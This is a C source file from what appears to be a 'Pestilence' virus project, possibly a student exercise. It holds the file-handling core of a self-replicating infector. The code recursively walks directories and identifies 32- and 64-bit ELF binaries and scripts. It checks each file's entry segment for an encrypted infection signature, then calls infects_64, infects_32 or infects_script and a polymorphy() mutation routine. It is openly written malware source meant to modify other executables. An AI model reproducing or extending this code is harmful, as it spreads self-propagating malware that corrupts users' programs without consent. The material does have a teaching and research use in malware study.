#include <ft_pestilence.h>

static bool handle_file_format(t_binary *binary)
{
    if(check_file_arch(binary))
        return true;
    if(check_script_format(binary))
        return true;
    return false;
}

static bool already_infected(t_binary *binary, const char *signature)
{
    if (binary->arch == ARCH64)
    {
        Elf64_Ehdr *eh = (Elf64_Ehdr *)binary->buffer;
        Elf64_Phdr *ph = (Elf64_Phdr *)(binary->buffer + eh->e_phoff);
        
        off_t stub_off = -1;
        for (int i = 0; i < eh->e_phnum; i++) {
            if (ph[i].p_type == PT_LOAD && ph[i].p_vaddr == eh->e_entry)
            {
                stub_off = ph[i].p_offset;
                break;
            }
        }
        if (stub_off < 0)
            return false;
    }
    else if (binary->arch == ARCH32)
    {
        Elf32_Ehdr *eh = (Elf32_Ehdr *)binary->buffer;
        Elf32_Phdr *ph = (Elf32_Phdr *)(binary->buffer + eh->e_phoff);

        off_t stub_off = -1;
        for (int i = 0; i < eh->e_phnum; i++)
        {
            if (ph[i].p_type == PT_LOAD && ph[i].p_vaddr == eh->e_entry)
            {
                stub_off = ph[i].p_offset;
                break;
            }
        }
        if (stub_off < 0)
            return false;
    }
    
    if(!memmem(binary->buffer, binary->file_size, signature, strlen(signature)))
        return false;
    return true;
}

int file_handler(char *path, bool recursive)
{
    struct dirent   *dir;
    // char            *str_path = str_decrypt(path);
    
    // if(!str_path)
    //     return 1;
    
    DIR     *tmp = opendir(path);
    int     ret = 0;
    char    *full_path;
    if(tmp)
    {
        while((dir = readdir(tmp)) != NULL)
        {
            if(recursive)
            {
                if(!ft_strcmp(dir->d_name, ".") || !ft_strcmp(dir->d_name, ".."))
                    continue;
                if(dir->d_type == DT_DIR)
                {
                    full_path = build_path(path, dir->d_name);
                    if(full_path)
                    {
                        ret = file_handler(full_path, true);
                        free(full_path);
                        full_path = NULL;
                        // if(str_path)
                        // {
                        //     free(str_path);
                        //     str_path = NULL;
                        // }
                    }
                    continue;
                }   
            }
            if(dir->d_type == DT_REG)
            {
                t_binary *binary = ft_calloc(1, sizeof(t_binary));
                if(!binary)
                {
                    closedir(tmp);
                    return 1;
                }
                full_path = build_path(path, dir->d_name);
                open_binary_in_memory(full_path, binary);
                if(!binary->buffer)
                {
                    free_binary(binary);
                    free(full_path);
                    full_path = NULL;
                    continue;
                }
                if(!handle_file_format(binary))
                {
                    free_binary(binary);
                    free(full_path);
                    full_path = NULL;
                    continue;
                }
                char *str = str_decrypt(PESTILENCE);
                if(!str || already_infected(binary, str))
                {
                    free_binary(binary);
                    free(full_path);
                    full_path = NULL;
                    if(str)
                        free(str);
                    continue;
                }
                if(str)
                    free(str);
                if(binary->arch == ARCH64)
                    ret = infects_64(binary, full_path);
                else if(binary->arch == ARCH32)
                    ret = infects_32(binary, full_path);
                else
                    ret = infects_script(binary, full_path);
                free_binary(binary);
                free(full_path);
                full_path = NULL;
                if (ret == 0)
                {
                    polymorphy();
                }
            }
        }
        closedir(tmp);
    }
    return ret;
}